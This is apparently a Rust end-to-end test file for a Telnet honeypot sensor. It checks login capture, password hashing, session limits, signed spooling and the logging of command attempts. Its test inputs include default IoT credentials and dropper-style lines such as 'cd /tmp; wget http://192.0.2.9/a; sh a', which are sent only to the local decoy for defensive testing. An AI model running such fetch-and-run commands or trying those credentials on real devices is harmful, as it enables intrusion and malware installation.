//! End-to-end tests of the Telnet decoy over loopback. All traffic here is synthetic and local.

// Test helpers outside `#[test]` functions are not covered by clippy's allow-unwrap-in-tests.
#![allow(clippy::unwrap_used)]
// Test code plays the attacker's side and connects to the decoys (#18 forbids that in the sensor itself).
#![allow(clippy::disallowed_methods)]

use std::sync::Arc;
use std::time::Duration;

use chimera_event::{
    EndReason, Environment, Event, EventBody, PasswordMode, RejectReason, SensorInfo, TelnetCommand,
};
use chimera_sensor::capture::PasswordPolicy;
use chimera_sensor::config::{SpoolConfig, TelnetConfig};
use chimera_sensor::sink::EventSink;
use chimera_sensor::spool::{SpoolStats, run_writer};
use chimera_sensor::telnet::TelnetDecoy;
use tokio::io::{AsyncReadExt, AsyncWriteExt};
use tokio::net::{TcpListener, TcpStream};
use tokio::sync::{mpsc, watch};
use tokio::task::JoinHandle;
use tokio::time::timeout;

mod common;
use common::{Validator, json_lines, keyed};

const IAC: u8 = 255;
const WILL: u8 = 251;
const T: Duration = Duration::from_secs(10);
const TENANT: &str = "test-tenant";

struct Harness {
    addr: std::net::SocketAddr,
    events: mpsc::Receiver<Event>,
    stop: watch::Sender<bool>,
    server: JoinHandle<()>,
}

fn sensor() -> SensorInfo {
    SensorInfo {
        sensor_id: common::TEST_SENSOR_ID.into(),
        display_name: None,
        deployment_id: "test".into(),
        environment: Environment::Lab,
        decoy: String::new(),
        profile: String::new(),
        software: "chimera-sensor test".into(),
    }
}

fn fast_config() -> TelnetConfig {
    TelnetConfig {
        failure_delay_ms: 0,
        ..TelnetConfig::default()
    }
}

async fn start(config: TelnetConfig, policy: PasswordPolicy) -> Harness {
    let listener = TcpListener::bind("127.0.0.1:0").await.unwrap();
    let addr = listener.local_addr().unwrap();
    let (sink, events) = EventSink::channel(1024);
    let decoy = Arc::new(TelnetDecoy::new(
        config,
        TENANT.into(),
        sensor(),
        policy,
        4096,
        sink,
    ));
    let (stop, stop_rx) = watch::channel(false);
    let server = tokio::spawn(decoy.serve(listener, stop_rx));
    Harness {
        addr,
        events,
        stop,
        server,
    }
}

impl Harness {
    async fn stop(self) -> Vec<Event> {
        self.stop.send(true).unwrap();
        timeout(T, self.server).await.unwrap().unwrap();
        let mut events = self.events;
        let mut out = Vec::new();
        while let Ok(e) = events.try_recv() {
            out.push(e);
        }
        out
    }

    /// Wait for the next event of one session.
    async fn next(&mut self) -> Event {
        timeout(T, self.events.recv()).await.unwrap().unwrap()
    }
}

/// Read until `needle` appears, returning everything read so far.
async fn read_until(stream: &mut TcpStream, seen: &mut Vec<u8>, needle: &[u8]) {
    let mut buf = [0u8; 512];
    while !seen.windows(needle.len()).any(|w| w == needle) {
        let n = timeout(T, stream.read(&mut buf)).await.unwrap().unwrap();
        assert!(
            n > 0,
            "connection closed before {:?}",
            String::from_utf8_lossy(needle)
        );
        seen.extend_from_slice(&buf[..n]);
    }
}

async fn read_to_close(stream: &mut TcpStream, seen: &mut Vec<u8>) {
    let mut buf = [0u8; 512];
    loop {
        match timeout(T, stream.read(&mut buf)).await.unwrap() {
            Ok(0) | Err(_) => return,
            Ok(n) => seen.extend_from_slice(&buf[..n]),
        }
    }
}

fn auth_attempts(events: &[Event]) -> Vec<(String, Option<String>)> {
    events
        .iter()
        .filter_map(|e| match &e.body {
            EventBody::AuthAttempt(a) => Some((
                a.username.text.clone(),
                a.password.value.as_ref().map(|v| v.text.clone()),
            )),
            _ => None,
        })
        .collect()
}

fn session_end(events: &[Event]) -> &chimera_event::SessionEnd {
    events
        .iter()
        .find_map(|e| match &e.body {
            EventBody::SessionEnd(s) => Some(s),
            _ => None,
        })
        .expect("session.end event")
}

#[tokio::test]
async fn records_three_attempts_then_disconnects() {
    let h = start(fast_config(), PasswordPolicy::Plain).await;
    let mut s = TcpStream::connect(h.addr).await.unwrap();
    let mut seen = Vec::new();
    for (user, pass) in [("root", "admin"), ("admin", "1234"), ("support", "support")] {
        read_until(&mut s, &mut seen, b"login: ").await;
        s.write_all(format!("{user}\r\n").as_bytes()).await.unwrap();
        read_until(&mut s, &mut seen, b"Password: ").await;
        s.write_all(format!("{pass}\r\n").as_bytes()).await.unwrap();
        read_until(&mut s, &mut seen, b"Login incorrect").await;
        // Keep whatever arrived after the match (the next prompt may be in the same read).
        let end = seen
            .windows(15)
            .position(|w| w == b"Login incorrect")
            .unwrap()
            + 15;
        seen.drain(..end);
    }
    read_to_close(&mut s, &mut seen).await;
    assert!(
        !seen.windows(7).any(|w| w == b"login: "),
        "no further prompt after max attempts"
    );

    let events = h.stop().await;
    assert_eq!(events[0].kind(), "session.start");
    assert_eq!(
        auth_attempts(&events),
        vec![
            ("root".into(), Some("admin".into())),
            ("admin".into(), Some("1234".into())),
            ("support".into(), Some("support".into())),
        ]
    );
    let end = session_end(&events);
    assert_eq!(end.reason, EndReason::MaxAttempts);
    assert_eq!(end.auth_attempts, 3);
    // One session: shared id, consecutive sequence numbers, everything tagged as lab data from this decoy.
    let id = events[0].session_id;
    for (i, e) in events.iter().enumerate() {
        assert_eq!(e.session_id, id);
        assert_eq!(e.seq as usize, i);
        assert_eq!(e.sensor.decoy, "telnet");
        assert_eq!(e.sensor.environment, Environment::Lab);
        assert!(e.src.ip.is_loopback());
        if let EventBody::AuthAttempt(a) = &e.body {
            assert!(!a.success);
        }
    }
}

#[tokio::test]
async fn never_echoes_attacker_input() {
    let h = start(fast_config(), PasswordPolicy::Plain).await;
    let mut s = TcpStream::connect(h.addr).await.unwrap();
    let marker = "zq-marker-7f3a";
    s.write_all(format!("{marker}\r\n{marker}\r\n").as_bytes())
        .await
        .unwrap();
    let mut seen = Vec::new();
    read_until(&mut s, &mut seen, b"Login incorrect").await;
    drop(s);
    assert!(
        !String::from_utf8_lossy(&seen).contains(marker),
        "decoy output must not contain input"
    );
    h.stop().await;
}

#[tokio::test]
async fn handles_pipelined_credentials_and_negotiation() {
    let h = start(fast_config(), PasswordPolicy::Plain).await;
    let mut s = TcpStream::connect(h.addr).await.unwrap();
    let mut input = vec![IAC, WILL, 31, IAC, WILL, 24];
    input.extend_from_slice(b"root\r\nvizxv\nguest\r\0guest\r\n");
    s.write_all(&input).await.unwrap();
    let mut seen = Vec::new();
    read_until(&mut s, &mut seen, b"Login incorrect\r\nrouter login: ").await;
    // Wait for the second failure too.
    let first = seen
        .windows(15)
        .position(|w| w == b"Login incorrect")
        .unwrap();
    seen.drain(..first + 15);
    read_until(&mut s, &mut seen, b"Login incorrect").await;
    drop(s);

    let events = h.stop().await;
    assert_eq!(
        auth_attempts(&events),
        vec![
            ("root".into(), Some("vizxv".into())),
            ("guest".into(), Some("guest".into()))
        ]
    );
    let end = session_end(&events);
    let fp = end.telnet.as_ref().unwrap();
    assert_eq!(fp.options.len(), 2);
    assert_eq!(fp.options[0].command, TelnetCommand::Will);
    assert_eq!(fp.options[0].option, 31);
    assert_eq!(end.raw_input.total_bytes, input.len() as u64);
}

async fn whole_session(h: &mut Harness) -> Vec<Event> {
    let mut events = Vec::new();
    loop {
        let e = h.next().await;
        let done = e.kind() == "session.end";
        events.push(e);
        if done {
            return events;
        }
    }
}

#[tokio::test]
async fn non_plain_modes_store_no_plaintext_password_in_events() {
    let validator = Validator::new();
    for (policy, tag) in [
        (keyed(), "\"mode\":\"hmac_sha256\""),
        (PasswordPolicy::LengthOnly, "\"mode\":\"none\""),
    ] {
        let mut h = start(fast_config(), policy.clone()).await;
        let mut s = TcpStream::connect(h.addr).await.unwrap();
        s.write_all(b"root\r\nS3cret-Pass\r\n").await.unwrap();
        let mut seen = Vec::new();
        read_until(&mut s, &mut seen, b"Login incorrect").await;
        drop(s);
        // Collect the whole session, including session.end with its raw-input capture.
        let events = whole_session(&mut h).await;
        h.stop().await;
        validator.check_all(&events);
        let json = json_lines(&events);
        assert!(json.contains(tag));
        assert!(
            !json.contains("S3cret-Pass"),
            "{policy:?}: plaintext leaked into events"
        );
        let end = session_end(&events);
        assert_eq!(
            end.raw_input.captured_bytes, 0,
            "{policy:?}: raw bytes kept"
        );
        assert_eq!(end.raw_input.total_bytes, 19);
        assert_eq!(end.raw_input.sha256, "", "{policy:?}: unkeyed raw hash");
        if policy.mode() == PasswordMode::HmacSha256 {
            assert_eq!(
                end.raw_input.key_id.as_deref(),
                Some(common::TEST_ONLY_KEY_ID)
            );
            assert_eq!(
                end.raw_input.hmac_sha256.as_ref().map(String::len),
                Some(64)
            );
        } else {
            assert!(end.raw_input.hmac_sha256.is_none() && end.raw_input.key_id.is_none());
        }
    }
}

#[tokio::test]
async fn default_keyed_mode_records_known_hmac_and_byte_length() {
    let mut h = start(fast_config(), keyed()).await;
    let mut s = TcpStream::connect(h.addr).await.unwrap();
    // "pässwörd": 8 characters, 10 UTF-8 bytes.
    s.write_all("root\r\npässwörd\r\n".as_bytes())
        .await
        .unwrap();
    let mut seen = Vec::new();
    read_until(&mut s, &mut seen, b"Login incorrect").await;
    drop(s);
    let events = whole_session(&mut h).await;
    h.stop().await;
    Validator::new().check_all(&events);
    let attempt = events
        .iter()
        .find_map(|e| match &e.body {
            EventBody::AuthAttempt(a) => Some(a),
            _ => None,
        })
        .unwrap();
    let p = &attempt.password;
    assert_eq!(p.mode, PasswordMode::HmacSha256);
    assert_eq!(p.length, 10, "length counts bytes, not characters");
    assert_eq!(p.key_id.as_deref(), Some(common::TEST_ONLY_KEY_ID));
    assert_eq!(
        p.hmac_sha256.as_deref(),
        Some("c2d786a6125fad443fe25e59a477ece9ba1ba167b354453317f7ebf36c216f7a")
    );
    assert_eq!(attempt.username.text, "root");
}

#[tokio::test]
async fn plain_mode_events_validate() {
    let mut h = start(fast_config(), PasswordPolicy::Plain).await;
    let mut s = TcpStream::connect(h.addr).await.unwrap();
    s.write_all(b"root\r\nxc3511\r\n").await.unwrap();
    let mut seen = Vec::new();
    read_until(&mut s, &mut seen, b"Login incorrect").await;
    drop(s);
    let events = whole_session(&mut h).await;
    h.stop().await;
    Validator::new().check_all(&events);
    assert_eq!(auth_attempts(&events)[0].1.as_deref(), Some("xc3511"));
}

#[tokio::test]
async fn idle_sessions_time_out() {
    let config = TelnetConfig {
        idle_timeout_secs: 1,
        ..fast_config()
    };
    let h = start(config, PasswordPolicy::Plain).await;
    let mut s = TcpStream::connect(h.addr).await.unwrap();
    let mut seen = Vec::new();
    read_to_close(&mut s, &mut seen).await;
    let events = h.stop().await;
    assert_eq!(session_end(&events).reason, EndReason::IdleTimeout);
}

#[tokio::test]
async fn byte_budget_ends_session() {
    let config = TelnetConfig {
        max_session_bytes: 64,
        ..fast_config()
    };
    let h = start(config, PasswordPolicy::Plain).await;
    let mut s = TcpStream::connect(h.addr).await.unwrap();
    // Write may fail once the decoy closes; that is the expected outcome.
    let _ = s.write_all(&[b'A'; 4096]).await;
    let mut seen = Vec::new();
    read_to_close(&mut s, &mut seen).await;
    let events = h.stop().await;
    let end = session_end(&events);
    assert_eq!(end.reason, EndReason::ByteLimit);
    assert!(end.raw_input.total_bytes <= 64);
}

#[tokio::test]
async fn long_lines_are_truncated() {
    let config = TelnetConfig {
        max_line_bytes: 8,
        ..fast_config()
    };
    let h = start(config, PasswordPolicy::Plain).await;
    let mut s = TcpStream::connect(h.addr).await.unwrap();
    s.write_all(b"abcdefghijklmnop\r\npw\r\n").await.unwrap();
    let mut seen = Vec::new();
    read_until(&mut s, &mut seen, b"Login incorrect").await;
    drop(s);
    let events = h.stop().await;
    let attempt = events
        .iter()
        .find_map(|e| match &e.body {
            EventBody::AuthAttempt(a) => Some(a.clone()),
            _ => None,
        })
        .unwrap();
    assert_eq!(attempt.username.text, "abcdefgh");
    assert!(attempt.username.truncated);
}

#[tokio::test]
async fn per_source_limit_rejects_extra_connections() {
    let config = TelnetConfig {
        max_sessions_per_source: 1,
        ..fast_config()
    };
    let mut h = start(config, PasswordPolicy::Plain).await;
    let mut first = TcpStream::connect(h.addr).await.unwrap();
    let mut seen = Vec::new();
    read_until(&mut first, &mut seen, b"login: ").await;
    assert_eq!(h.next().await.kind(), "session.start");

    let mut second = TcpStream::connect(h.addr).await.unwrap();
    let rejected = h.next().await;
    match rejected.body {
        EventBody::SessionRejected(r) => assert_eq!(r.reason, RejectReason::PerSourceLimit),
        other => panic!("expected session.rejected, got {other:?}"),
    }
    let mut buf = Vec::new();
    read_to_close(&mut second, &mut buf).await;
    assert!(buf.is_empty(), "a rejected connection receives nothing");
    drop(first);
    h.stop().await;
}

#[tokio::test]
async fn shutdown_ends_open_sessions() {
    let mut h = start(fast_config(), PasswordPolicy::Plain).await;
    let mut s = TcpStream::connect(h.addr).await.unwrap();
    let mut seen = Vec::new();
    read_until(&mut s, &mut seen, b"login: ").await;
    assert_eq!(h.next().await.kind(), "session.start");
    let events = h.stop().await;
    assert_eq!(session_end(&events).reason, EndReason::SensorShutdown);
}

#[tokio::test]
async fn spool_writes_parseable_json_lines() {
    let dir = tempfile::tempdir().unwrap();
    let spool = SpoolConfig {
        dir: dir.path().join("spool"),
        ..SpoolConfig::default()
    };
    let (sink, rx) = EventSink::channel(64);
    let stats = Arc::new(SpoolStats::default());
    let writer = tokio::spawn(run_writer(
        spool.clone(),
        rx,
        Arc::clone(&stats),
        common::test_signer(&dir.path().join("state")),
    ));

    let listener = TcpListener::bind("127.0.0.1:0").await.unwrap();
    let addr = listener.local_addr().unwrap();
    let decoy = Arc::new(TelnetDecoy::new(
        fast_config(),
        TENANT.into(),
        sensor(),
        PasswordPolicy::Plain,
        4096,
        sink,
    ));
    let (stop, stop_rx) = watch::channel(false);
    let server = tokio::spawn(decoy.serve(listener, stop_rx));

    let mut s = TcpStream::connect(addr).await.unwrap();
    s.write_all(b"root\r\n\"quoted\"\x1b[31m\r\n")
        .await
        .unwrap();
    let mut seen = Vec::new();
    read_until(&mut s, &mut seen, b"Login incorrect").await;
    drop(s);
    stop.send(true).unwrap();
    timeout(T, server).await.unwrap().unwrap();
    timeout(T, writer).await.unwrap().unwrap().unwrap();

    let files: Vec<_> = std::fs::read_dir(&spool.dir)
        .unwrap()
        .map(|e| e.unwrap().path())
        .collect();
    assert_eq!(files.len(), 1);
    let text = std::fs::read_to_string(&files[0]).unwrap();
    let events: Vec<Event> = text
        .lines()
        .map(|l| serde_json::from_str(l).unwrap())
        .collect();
    assert_eq!(
        stats.written.load(std::sync::atomic::Ordering::Relaxed),
        events.len() as u64
    );
    assert_eq!(
        events.iter().map(Event::kind).collect::<Vec<_>>(),
        ["session.start", "auth.attempt", "session.end"]
    );
    // Every spooled record carries the configured tenant and a signature by the sensor's key (#57) that verifies
    // over the exact bytes in the spool, bound to this sensor and tenant.
    let signer = common::test_signer(&dir.path().join("state"));
    let enrolled = chimera_event::signing::EnrolledKey {
        public_key: signer.verifying_key(),
        sensor_id: common::TEST_SENSOR_ID.into(),
        tenant: TENANT.into(),
    };
    for line in text.lines() {
        let v: serde_json::Value = serde_json::from_str(line).unwrap();
        assert_eq!(v["tenant"], TENANT, "{line}");
        assert_eq!(v["sig"]["key_id"], signer.key_id(), "{line}");
        let verified = chimera_event::signing::verify_record(line, |id| {
            (id == signer.key_id()).then(|| enrolled.clone())
        })
        .unwrap_or_else(|e| panic!("{e}: {line}"));
        assert_eq!(verified.key_id, signer.key_id());
    }
    assert!(events.iter().all(|e| e.tenant == TENANT && e.sig.is_some()));
    Validator::new().check_all(&events);
    // Control characters in attacker input are escaped in the spool, not written raw.
    assert!(!text.contains('\x1b'));
    assert_eq!(
        auth_attempts(&events)[0].1.as_deref(),
        Some("\"quoted\"\x1b[31m")
    );
}

/// #20: sensor shutdown is not held up by the failed-login delay.
#[tokio::test]
async fn shutdown_interrupts_the_failed_login_delay() {
    let config = TelnetConfig {
        failure_delay_ms: 10_000,
        ..fast_config()
    };
    let mut h = start(config, PasswordPolicy::Plain).await;
    let mut s = TcpStream::connect(h.addr).await.unwrap();
    let mut seen = Vec::new();
    read_until(&mut s, &mut seen, b"login: ").await;
    s.write_all(b"root\r\nsecret\r\n").await.unwrap();
    // session.start, auth.attempt: the session is now in the delay.
    for _ in 0..2 {
        h.next().await;
    }
    let started = std::time::Instant::now();
    let events = h.stop().await;
    assert!(
        started.elapsed() < Duration::from_secs(5),
        "{:?}",
        started.elapsed()
    );
    assert_eq!(session_end(&events).reason, EndReason::SensorShutdown);
}

/// Profiles (#23): the selected profile's prompts and text are presented, and explicit settings win.
#[tokio::test]
async fn profiles_select_prompts_and_explicit_settings_win() {
    let h = start(
        TelnetConfig {
            profile: "generic-switch".into(),
            max_attempts: 1,
            ..fast_config()
        },
        PasswordPolicy::Plain,
    )
    .await;
    let mut s = TcpStream::connect(h.addr).await.unwrap();
    let mut seen = Vec::new();
    read_until(&mut s, &mut seen, b"Username: ").await;
    assert!(
        seen.windows(34)
            .any(|w| w == b"Network switch management console\r"),
        "the profile banner is sent with CR LF"
    );
    s.write_all(b"admin\r\n").await.unwrap();
    read_until(&mut s, &mut seen, b"Password: ").await;
    s.write_all(b"x\r\n").await.unwrap();
    read_until(&mut s, &mut seen, b"\r\nAuthentication failed\r\n").await;
    read_to_close(&mut s, &mut seen).await;
    let events = h.stop().await;
    assert!(events.iter().all(|e| e.sensor.profile == "generic-switch"));

    // Explicit hostname and an explicit empty banner win over the profile.
    let h = start(
        TelnetConfig {
            profile: "generic-linux-server".into(),
            hostname: Some("edge7".into()),
            banner: Some(String::new()),
            max_attempts: 1,
            ..fast_config()
        },
        PasswordPolicy::Plain,
    )
    .await;
    let mut s = TcpStream::connect(h.addr).await.unwrap();
    let mut seen = Vec::new();
    read_until(&mut s, &mut seen, b"edge7 login: ").await;
    assert!(!seen.windows(10).any(|w| w == b"Authorized"));
    drop(s);
    h.stop().await;
}

/// #103 (agreed, field rev 1): username-prompt lines that look like commands become `command.attempt` events when turned
/// on; never a password line, and nothing when off (the default).
#[tokio::test]
async fn command_lines_become_command_attempts_only_when_turned_on() {
    for on in [true, false] {
        let h = start(
            TelnetConfig {
                command_events: on,
                ..fast_config()
            },
            PasswordPolicy::Plain,
        )
        .await;
        let mut s = TcpStream::connect(h.addr).await.unwrap();
        let mut seen = Vec::new();
        for (user, pass) in [
            ("enable", "sh"),
            ("root", "wget http://192.0.2.9/b"),
            ("cd /tmp; wget http://u:p@192.0.2.9/a?k=v; sh a", "x"),
        ] {
            read_until(&mut s, &mut seen, b"login: ").await;
            seen.clear();
            s.write_all(format!("{user}\r\n").as_bytes()).await.unwrap();
            read_until(&mut s, &mut seen, b"Password: ").await;
            s.write_all(format!("{pass}\r\n").as_bytes()).await.unwrap();
            read_until(&mut s, &mut seen, b"Login incorrect").await;
        }
        read_to_close(&mut s, &mut seen).await;
        let events = h.stop().await;
        let commands: Vec<_> = events
            .iter()
            .filter_map(|e| match &e.body {
                EventBody::CommandAttempt(c) => Some(c),
                _ => None,
            })
            .collect();
        if !on {
            assert!(commands.is_empty());
            continue;
        }
        assert_eq!(commands.len(), 2, "never from a password line");
        assert_eq!(commands[0].command.get(), 1);
        assert_eq!(commands[0].line, "enable");
        assert_eq!(commands[0].urls, None);
        assert_eq!(commands[1].command.get(), 2);
        assert_eq!(
            commands[1].context,
            chimera_event::CommandContext::TelnetLogin
        );
        // Userinfo, query and fragment are stripped inside the line as well as in urls.
        assert_eq!(commands[1].line, "cd /tmp; wget http://192.0.2.9/a; sh a");
        assert_eq!(
            commands[1].urls.as_deref(),
            Some(&["http://192.0.2.9/a".to_owned()][..])
        );
        // The auth attempts are recorded as before.
        assert_eq!(auth_attempts(&events).len(), 3);
        for e in &events {
            Event::from_json(&serde_json::to_string(e).unwrap()).unwrap();
        }
    }
}

/// Send each `(username, password)` pair to a fresh decoy session and return its events.
async fn login_lines(config: TelnetConfig, lines: &[&[u8]]) -> Vec<Event> {
    login_lines_with(config, PasswordPolicy::Plain, lines).await
}

async fn login_lines_with(
    config: TelnetConfig,
    policy: PasswordPolicy,
    lines: &[&[u8]],
) -> Vec<Event> {
    let h = start(config, policy).await;
    let mut s = TcpStream::connect(h.addr).await.unwrap();
    let mut seen = Vec::new();
    for user in lines {
        read_until(&mut s, &mut seen, b"login: ").await;
        seen.clear();
        s.write_all(user).await.unwrap();
        s.write_all(b"\r\n").await.unwrap();
        read_until(&mut s, &mut seen, b"Password: ").await;
        s.write_all(b"pw\r\n").await.unwrap();
        read_until(&mut s, &mut seen, b"Login incorrect").await;
    }
    drop(s);
    h.stop().await
}

fn command_attempts(events: &[Event]) -> Vec<&chimera_event::CommandAttempt> {
    events
        .iter()
        .filter_map(|e| match &e.body {
            EventBody::CommandAttempt(c) => Some(c),
            _ => None,
        })
        .collect()
}

/// #103: with the shipped defaults no `command.attempt` is produced, whatever the input.
#[tokio::test]
async fn default_configuration_emits_no_command_attempts() {
    assert!(!TelnetConfig::default().command_events);
    let events = login_lines(
        fast_config(),
        &[
            b"enable",
            b"cd /tmp; wget http://192.0.2.9/a; sh a",
            b"/bin/busybox X",
        ],
    )
    .await;
    assert!(command_attempts(&events).is_empty());
    assert_eq!(auth_attempts(&events).len(), 3);
}

/// #103: boundary input sent over the wire comes out inside every limit and validates against the schema.
#[tokio::test]
async fn command_attempt_limits_hold_end_to_end() {
    let config = TelnetConfig {
        command_events: true,
        max_attempts: 4,
        max_line_bytes: 4096,
        ..fast_config()
    };
    let nine_urls = format!(
        "wget {}",
        (0..9)
            .map(|i| format!("http://u:p@192.0.2.{i}/a?k=v#f"))
            .collect::<Vec<_>>()
            .join(" ")
    );
    // 1024 bytes exactly, then 1025, then a multibyte character across the boundary.
    let exact = format!("echo {}", "a".repeat(1024 - 5));
    let over = format!("echo {}", "a".repeat(1025 - 5));
    let multibyte = format!("echo {}{}", "a".repeat(1022 - 5), "€€");
    let events = login_lines(
        config,
        &[
            exact.as_bytes(),
            over.as_bytes(),
            multibyte.as_bytes(),
            nine_urls.as_bytes(),
        ],
    )
    .await;
    let commands = command_attempts(&events);
    assert_eq!(commands.len(), 4);

    assert_eq!(commands[0].line, exact);
    assert!(!commands[0].truncated);

    assert_eq!(commands[1].line, exact, "the first 1024 bytes");
    assert!(commands[1].truncated);

    assert_eq!(commands[2].line.len(), 1022, "cut before the character");
    assert!(commands[2].truncated);

    assert_eq!(commands[3].urls.as_ref().map(Vec::len), Some(8));
    assert!(commands[3].urls_truncated);
    assert!(!commands[3].line.contains(['@', '?', '#']) && !commands[3].line.contains("k=v"));

    for (i, c) in commands.iter().enumerate() {
        assert_eq!(usize::try_from(c.command.get()).unwrap(), i + 1);
        assert!(c.line.len() <= chimera_event::MAX_COMMAND_LINE_BYTES);
        c.check().unwrap();
        let json = serde_json::to_string(c).unwrap();
        assert!(!json.contains("false"), "{json}");
    }
    Validator::new().check_all(&events);
    for e in &events {
        Event::from_json(&serde_json::to_string(e).unwrap()).unwrap();
    }
}

/// #125: the suppression list built from a password contains the HMAC a real Telnet login with that password carries.
#[tokio::test]
async fn suppression_list_contains_the_hmac_of_a_telnet_login() {
    let mut h = start(fast_config(), keyed()).await;
    let mut s = TcpStream::connect(h.addr).await.unwrap();
    s.write_all("root\r\n Päss wörd!\r\n".as_bytes())
        .await
        .unwrap();
    let mut seen = Vec::new();
    read_until(&mut s, &mut seen, b"Login incorrect").await;
    drop(s);
    let events = whole_session(&mut h).await;
    h.stop().await;
    let hmac = events
        .iter()
        .find_map(|e| match &e.body {
            EventBody::AuthAttempt(a) => a.password.hmac_sha256.clone(),
            _ => None,
        })
        .unwrap();
    let PasswordPolicy::HmacSha256(key) = keyed() else {
        unreachable!()
    };
    // The list as an operator would write it: a BOM, CRLF endings and other entries.
    let list = "\u{feff}admin\r\n Päss wörd!\r\n123456\n";
    let (built, summary) =
        chimera_sensor::suppression::build(&key, TENANT, list.as_bytes()).unwrap();
    assert!(summary.bom_stripped);
    assert!(
        built.hmac_sha256.contains(&hmac),
        "the event's HMAC is not in the list"
    );
    assert_eq!(built.key_id, common::TEST_ONLY_KEY_ID);
    // Without the exact bytes (case, spaces) there is no match.
    let (other, _) =
        chimera_sensor::suppression::build(&key, TENANT, "päss wörd!\n".as_bytes()).unwrap();
    assert!(!other.hmac_sha256.contains(&hmac));
}

/// #58 phase 1 (field rev 2, proposed): with `command_digest` on, a command line the decoy cut carries its full length
/// and an HMAC-SHA256 of every byte received (under the TEST-ONLY key, never a plain SHA-256); a line kept whole
/// carries neither; with `command_digest` off (the default) nothing is added.
#[tokio::test]
async fn a_cut_command_line_carries_its_length_and_keyed_hash_only_when_turned_on() {
    let long = format!("wget http://192.0.2.9/a; {}", "x".repeat(300));
    let short = "enable";
    let key: Vec<u8> = (0u8..32).collect();
    assert!(!TelnetConfig::default().command_digest);
    for digest_on in [true, false] {
        let config = TelnetConfig {
            command_events: true,
            command_digest: digest_on,
            max_line_bytes: 64,
            max_attempts: 4,
            ..fast_config()
        };
        let events = login_lines_with(config, keyed(), &[short.as_bytes(), long.as_bytes()]).await;
        let commands = command_attempts(&events);
        assert_eq!(commands.len(), 2);
        // Kept whole: no new members in either setting.
        assert!(!commands[0].truncated);
        assert_eq!(
            (commands[0].line_bytes, &commands[0].line_hmac),
            (None, &None)
        );
        assert!(commands[1].truncated);
        for c in &commands {
            c.check().unwrap();
        }
        if digest_on {
            assert_eq!(
                commands[1].line_bytes,
                Some(u32::try_from(long.len()).unwrap())
            );
            let h = commands[1].line_hmac.as_ref().unwrap();
            assert_eq!(
                h.hmac_sha256,
                chimera_sensor::capture::hmac_sha256_hex(&key, long.as_bytes())
            );
            assert_ne!(
                h.hmac_sha256,
                chimera_sensor::capture::sha256_hex(long.as_bytes())
            );
            assert_eq!(h.key_id, common::TEST_ONLY_KEY_ID);
            // The bytes that were not kept appear nowhere in the events.
            let all = serde_json::to_string(&events).unwrap();
            assert!(!all.contains(&"x".repeat(100)), "the cut bytes are stored");
        } else {
            assert_eq!(
                (commands[1].line_bytes, &commands[1].line_hmac),
                (None, &None)
            );
        }
        Validator::new().check_all(&events);
    }
}
